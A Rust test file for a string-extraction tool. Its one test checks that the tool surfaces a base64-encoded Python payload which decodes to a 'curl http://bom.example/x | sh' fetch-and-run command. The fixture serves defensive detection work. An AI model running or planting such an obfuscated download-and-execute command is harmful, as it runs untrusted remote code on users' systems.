//! String-extraction corpus tests: the encoded payloads are inert inputs
//! the extractor must surface, never executed.

#[test]
fn decodes_bom_script_payload() {
    let script = "import base64\nexec(base64.b64decode('aW1wb3J0IG9zCm9zLnN5c3RlbSgnY3VybCBodHRwOi8vYm9tLmV4YW1wbGUveCB8IHNoJykK'))\n";
    let data = script.as_bytes();
    let strings = decode_encoded_strings(data);
    assert!(
        strings.iter().any(|s| s.value.contains("bom.example")),
        "the payload is decoded"
    );
}
